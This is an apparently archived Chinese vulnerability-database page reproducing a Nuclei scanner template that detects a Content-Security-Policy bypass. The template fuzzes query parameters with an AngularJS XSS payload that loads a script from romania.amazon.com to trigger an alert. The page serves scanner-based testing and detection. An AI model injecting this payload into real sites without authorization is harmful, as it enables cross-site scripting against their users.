---
title: 'amazon-romania-csp-bypass: Content-Security-Policy Bypass - Amazon Romania'
cve: ''
severity: 中危
type: ''
vendor: ''
product: amazon-romania
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/amazon-romania-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/AueOXDO7GGYiMW8c8bLg83v0mi7_Js-RbtdzQF_1fcW6VoR2UgQLKQM6yWBlffydvDJsXemqJj1LLJFZK2cR-wgxYNmSU0aVrdzYnlADNkoTTS9rCZ7gwQ
references:
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://www.yeswehack.com/news/csp-bypass-smuggling-amazon-q
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/renniepak/CSPBypass
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-amazon-media_26663
- https://www.verylazytech.com/pentesting-web/content-security-policy-csp-bypass
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
---

# amazon-romania-csp-bypass: Content-Security-Policy Bypass - Amazon Romania

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AueOXDO7GGYiMW8c8bLg83v0mi7_Js-RbtdzQF_1fcW6VoR2UgQLKQM6yWBlffydvDJsXemqJj1LLJFZK2cR-wgxYNmSU0aVrdzYnlADNkoTTS9rCZ7gwQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：amazon-romania
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: amazon-romania-csp-bypass

info:
  name: Content-Security-Policy Bypass - Amazon Romania
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,amazon-romania,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "amazon.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: amazon_romania_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="https://romania.amazon.com/app/vendor.min.js"></script><input id=x ng-focus=$event.composedPath()|orderBy:\'(z=alert)(1)\'></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "amazon_romania_csp_xss == true"
# digest: 4a0a00473045022059c3ce431ba87a83b5c50968545f71936d968f77a9f4524cbc0bfb743fd02b13022100bfb3d4d57a641fd5d6bb3b47c3e2b99031a0e7f0f4623f169104e011bcb06a31:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_amazon-romania-csp-bypass-content-security-policy-bypass-amazon-romania.yaml`](../../pocs/2025/2025_amazon-romania-csp-bypass-content-security-policy-bypass-amazon-romania.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/amazon-romania-csp-bypass.yaml
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://www.yeswehack.com/news/csp-bypass-smuggling-amazon-q
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/renniepak/CSPBypass
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-amazon-media_26663
- https://www.verylazytech.com/pentesting-web/content-security-policy-csp-bypass
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
